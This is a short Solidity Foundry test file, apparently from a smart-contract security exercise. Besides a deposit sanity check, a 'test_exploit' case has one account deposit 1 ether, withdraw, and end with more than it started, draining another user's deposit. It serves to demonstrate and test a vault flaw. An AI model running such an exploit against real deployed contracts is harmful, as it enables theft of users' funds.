// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "../src/Vault.sol";
contract Dry is Test {
  Vault v; address a = address(0xA11CE); address b = address(0xB0B);
  function setUp() public { v = new Vault(address(0)); vm.deal(a, 2 ether); vm.deal(b, 10 ether); vm.prank(b); v.deposit{value: 10 ether}(); }
  function test_sanity() public { vm.prank(a); v.deposit{value: 1 ether}(); assertEq(v.bal(a), 1 ether); }
  function test_exploit() public { vm.startPrank(a); v.deposit{value: 1 ether}(); v.withdraw(); vm.stopPrank(); assertGt(a.balance, 2 ether); }
}
